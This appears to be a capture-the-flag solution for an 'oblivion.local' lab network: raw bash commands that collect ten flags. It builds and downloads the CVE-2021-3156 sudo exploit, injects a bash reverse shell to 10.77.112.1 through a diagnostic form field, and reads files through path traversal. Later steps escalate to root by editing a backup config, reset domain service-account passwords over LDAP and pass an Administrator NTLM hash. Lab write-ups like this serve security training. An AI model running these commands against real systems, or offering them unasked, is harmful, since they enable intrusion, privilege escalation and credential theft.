```bash
cd ~
rm -rf CVE-2021-3156
git clone https://github.com/blasty/CVE-2021-3156.git
cd CVE-2021-3156
make
gcc -std=c99 -static -o sudo-hax-me-a-sandwich hax.c
base64 -w0 sudo-hax-me-a-sandwich > trigger.b64
base64 -w0 'libnss_X/P0P_SH3LLZ_ .so.2' > nss.b64
python3 -m http.server 4444 --bind 0.0.0.0
```

```bash
curl -s 'http://dev.oblivion.local/img.php?file=%252fvar%252fbackups%252fadmin_auth.cfg' -H 'Host: dev.oblivion.local'
curl -s -c cookies.txt -H 'Host: admin.oblivion.local' -d 'login=1&username=admin&password=OblivionControl%232026' http://admin.oblivion.local/index.php
curl -s -b cookies.txt http://admin.oblivion.local/dashboard.php -H 'Host: admin.oblivion.local' --data-urlencode 'diagnose=1' --data-urlencode $'target_host=127.0.0.1\nbash -c \'bash -i >& /dev/tcp/10.77.112.1/4445 0>&1\''
```


```bash
rlwrap nc -lvnp 4445
```

## D-SRV01: flag 1

```bash
cat /var/www/flag1.txt
```

## D-SRV01: flag 2 (CVE-2021-3156)

```bash
mkdir -p /tmp/.cve/libnss_X
curl -sS -o /tmp/.cve/trigger.b64 http://10.77.112.1:4444/trigger.b64
curl -sS -o /tmp/.cve/nss.b64 http://10.77.112.1:4444/nss.b64
base64 -d /tmp/.cve/trigger.b64 > /tmp/.cve/sudo-hax-me-a-sandwich
chmod 755 /tmp/.cve/sudo-hax-me-a-sandwich
base64 -d /tmp/.cve/nss.b64 > '/tmp/.cve/libnss_X/P0P_SH3LLZ_ .so.2'
cd /tmp/.cve
printf 'id -u; cat /root/flag2.txt\n' | ./sudo-hax-me-a-sandwich 1
```


```bash
PW=$(printf 'A%.0s' $(seq 1 300))
(sleep 1.2; printf '%s\n' "$PW"; sleep 1.5) | script -qec "ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 svc-backup@10.77.113.10" /dev/null
```


```bash
cat /home/svc-backup/flag3.txt
echo 'BACKUP_PRE_CMD="/bin/bash -p"' >> /etc/oblivion/backup.conf
sudo /usr/local/bin/oblivion-backup
id
cat /root/flag4.txt
cat /root/domain_credentials.txt
```


```bash
ssh -o StrictHostKeyChecking=no domain-user@10.77.114.20
```

## PC-SRV01: flag 5

```bash
cat /home/domain-user/flag5.txt
```

## PC-SRV01: flag 6

ldapsearch -x -H ldap://10.77.114.10 -D 'domain-user@oblivion.local' -w 'OblivionMember#2026'  -b 'DC=oblivion,DC=local' '(servicePrincipalName=*)' sAMAccountName servicePrincipalName

ldapsearch -x -H ldap://10.77.114.10 -D 'domain-user@oblivion.local' -w 'OblivionMember#2026' \
  -b 'DC=oblivion,DC=local' '(sAMAccountName=domain-user)' memberOf description

ldapsearch -x -H ldap://10.77.114.10 -D 'domain-user@oblivion.local' -w 'OblivionMember#2026' \
  -b 'DC=oblivion,DC=local' '(objectClass=group)' sAMAccountName member

ldapsearch -x -H ldap://10.77.114.10 -D 'domain-user@oblivion.local' -w 'OblivionMember#2026' \
  -b 'DC=oblivion,DC=local' '(userAccountControl:1.2.840.113556.1.4.803:=4194304)' sAMAccountName

```bash
smbclient //10.77.114.10/netlogon -U 'domain-user%OblivionMember#2026' -c 'get flag6.txt /tmp/f6; exit'
cat /tmp/f6
```

## PC-SRV01: flag 7

```bash
smbclient //10.77.114.10/sql-backup -U 'svc-sql%Winter2025!' -c 'get flag7.txt /tmp/f7; exit'
cat /tmp/f7
```

## PC-SRV01: flag 8

```bash
NEWPW='OblivionNewBackup#2026'
B64=$(printf '"%s"' "$NEWPW" | iconv -f utf-8 -t utf-16le | base64 -w0)
printf 'dn: CN=svc-backup-agent,OU=ServiceAccounts,DC=oblivion,DC=local\nchangetype: modify\nreplace: unicodePwd\nunicodePwd:: %s\n' "$B64" > /tmp/pw8.ldif
ldapmodify -H ldap://10.77.114.10 -D 'domain-user@oblivion.local' -w 'OblivionMember#2026' -f /tmp/pw8.ldif
smbclient //10.77.114.10/backup -U 'svc-backup-agent%OblivionNewBackup#2026' -c 'get flag8.txt /tmp/f8; exit'
cat /tmp/f8
```

## PC-SRV01: flag 9

```bash
NEWPW='OblivionNewDCSync#2026'
B64=$(printf '"%s"' "$NEWPW" | iconv -f utf-8 -t utf-16le | base64 -w0)
printf 'dn: CN=svc-dcsync-agent,OU=Tier0,DC=oblivion,DC=local\nchangetype: modify\nreplace: unicodePwd\nunicodePwd:: %s\n' "$B64" > /tmp/pw9.ldif
ldapmodify -H ldap://10.77.114.10 -D 'svc-sql@oblivion.local' -w 'Winter2025!' -f /tmp/pw9.ldif
smbclient //10.77.114.10/tier0-staging -U 'svc-dcsync-agent%OblivionNewDCSync#2026' -c 'get flag9.txt /tmp/f9; exit'
cat /tmp/f9
```

## PC-SRV01: flag 10

```bash
smbclient //10.77.114.10/admin$ -U 'Administrator' --pw-nt-hash 8d75e06775e042b1c944d2dc018f12ad -c 'get flag10.txt /tmp/f10; exit'
cat /tmp/f10
```
